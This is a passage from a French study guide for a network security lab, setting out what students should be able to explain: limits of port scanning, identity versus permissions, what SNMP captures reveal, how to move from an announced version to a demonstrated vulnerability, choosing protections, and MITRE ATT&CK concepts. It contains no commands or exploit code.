Un hôte peut répondre sans présenter de port ouvert parmi les ports testés. C’est arrivé avec `172.21.0.14`.

Les limites à reconnaître sont :

- une sélection de ports incomplète ;
- les ports UDP non testés par un scan uniquement TCP ;
- un filtrage éventuel ;
- une version inconnue ou simplement annoncée.

Le scan TCP par défaut porte sur les **1 000 ports les plus courants**, et non les ports numérotés de 1 à 1 000.

**NSE** ajoute des vérifications ciblées. Le script Redis du TP révèle notamment un rôle `master` : c’est une information de configuration, sans preuve automatique de vulnérabilité.

**À savoir expliquer :** un hôte actif, un port ouvert, une version annoncée et une vulnérabilité démontrée sont des observations différentes.

## 3. Distinguer identité, secret utilisé et permissions

L’**authentification** établit une identité ; l’**autorisation** détermine ce qu’elle peut faire.

Dans le laboratoire, les conditions d’accès diffèrent :

| Situation | Condition d’accès |
|---|---|
| Lecture de `public` sans identifiants personnels | Accès invité |
| Lecture de `staff` avec `jdoe` | Compte fourni |
| Connexion MySQL avec `root` | Compte administrateur fourni |
| Interrogation SNMP avec `public` | Secret partagé |

L’accès de `jdoe` à `staff` montre les droits de ce compte. Un compte valide ne possède pas automatiquement tous les droits.

La découverte d’un autre secret dans un document ne démontre pas qu’il fonctionne ailleurs : sa réutilisation doit être testée dans le périmètre autorisé avant de conclure à un nouvel accès.

**À savoir expliquer :** avec quelle identité ou quel secret l’accès a réussi, et quelles opérations ont réellement été autorisées.

## 4. Expliquer ce qu’une capture permet de voir

Dans l’exemple SNMPv2c, le champ `community` peut révéler `public` en clair. Un observateur ayant accès à ces paquets peut donc lire ce secret.

Le chiffrement protège le contenu des échanges contre un observateur dépourvu des clés nécessaires. Il laisse généralement visibles :

- les adresses IP ;
- les ports ;
- les tailles des paquets ;
- leur chronologie.

Une communication chiffrée reste observable sur le réseau. Ce qui peut être capturé dépend également du point d’observation.

Pour SNMPv3, le niveau **`authPriv`** apporte l’authentification et le chiffrement.

**À savoir expliquer :** ce qui est directement lisible dans la capture et ce que le chiffrement protège ou laisse observable.

## 5. Passer d’une version annoncée à une vulnérabilité démontrée

Le raisonnement attendu est :

**Version observée → avis de vulnérabilité → conditions nécessaires → test autorisé → résultat et limites.**

Un avis peut exiger une version précise **et** une configuration particulière. Les avis Apache du cas étudié distinguent notamment la lecture de fichiers et l’exécution de code selon les conditions présentes.

Un **path traversal** consiste à manipuler un chemin pour atteindre des fichiers hors du répertoire normalement prévu.

Si un test renvoie réellement le contenu de `/etc/passwd`, il démontre la lecture de ce fichier. Il ne démontre pas, à lui seul :

- l’obtention des mots de passe ;
- l’exécution de commandes ;
- un accès administrateur.

Un résultat de recherche SearchSploit fournit une piste à examiner ; il ne démontre pas que la cible est exploitable.

**À savoir expliquer :** pourquoi le test est pertinent et quel impact sa réponse prouve réellement.

## 6. Choisir une protection adaptée et comprendre ATT&CK

| Protection | Ce qu’elle cherche à limiter |
|---|---|
| **Droits et moindre privilège** | Les données et opérations accessibles à chaque compte. |
| **Zones et filtrage réseau** | Les machines pouvant joindre un service. |
| **Chiffrement** | La lecture du contenu des échanges par un observateur du réseau. |
| **Patch** | Une vulnérabilité logicielle corrigée par la mise à jour. |

Pour le constat SNMP : proposer SNMPv3 avec authentification et chiffrement, réserver l’accès à la supervision, puis vérifier que la supervision autorisée fonctionne toujours.

Pour SMB : réserver les documents internes aux comptes autorisés et vérifier que le personnel conserve son accès légitime.

**Toute protection proposée doit être accompagnée d’une vérification : l’exposition est réduite et l’usage légitime fonctionne encore.**

Pour ATT&CK :

- la **tactique** représente l’objectif ;
- la **technique** représente le moyen employé.

Par exemple, obtenir des identifiants est un objectif ; les récupérer dans du trafic réseau est un moyen. La matrice ne décrit pas un parcours obligatoire à suivre dans l’ordre.

## Rôle des outils

| Outil | À quoi sert-il ? |
|---|---|
| **Nmap** | Découvrir des hôtes, scanner des ports et identifier des services. |
| **NSE** | Effectuer des vérifications ciblées grâce aux scripts de Nmap. |
| **smbclient** | Énumérer des partages SMB et accéder aux fichiers selon les permissions. |
| **Client SQL** | Se connecter à une base et exécuter des requêtes avec les droits du compte utilisé. |
| **snmpwalk** | Parcourir les informations fournies par un agent SNMP. |
| **tshark** | Capturer et analyser des paquets en ligne de commande. |
| **Wireshark** | Examiner graphiquement une capture et les champs des paquets. |
| **searchsploit** | Rechercher des références d’exploits publics dans Exploit Database ; un résultat reste une piste à vérifier. |
| **curl** | Envoyer des requêtes, notamment HTTP, et examiner les réponses du serveur. |

## Ce que l’énoncé ne demande pas d’apprendre par cœur

- Les commandes et leurs options.
- Les OID.
- Les versions et numéros de CVE.
- Les codes ATT&CK et les noms des incidents.
- Les détails du shell optionnel.
- La configuration d’un IDS.

## Références pour approfondir

- [MITRE ATT&CK — Tactiques et techniques](https://attack.mitre.org/resources/faq/)
- [Apache HTTP Server — Avis de vulnérabilités](https://httpd.apache.org/security/vulnerabilities_24.html)
- [IETF — TLS 1.3](https://www.rfc-editor.org/rfc/rfc8446.html)
- [Cisco — Sécurité SNMP et niveau authPriv](https://www.cisco.com/c/en/us/support/docs/ip/simple-network-management-protocol-snmp/20370-snmpsecurity-20370.html)
- [Exploit Database — Manuel SearchSploit](https://www.exploit-db.com/searchsploit)


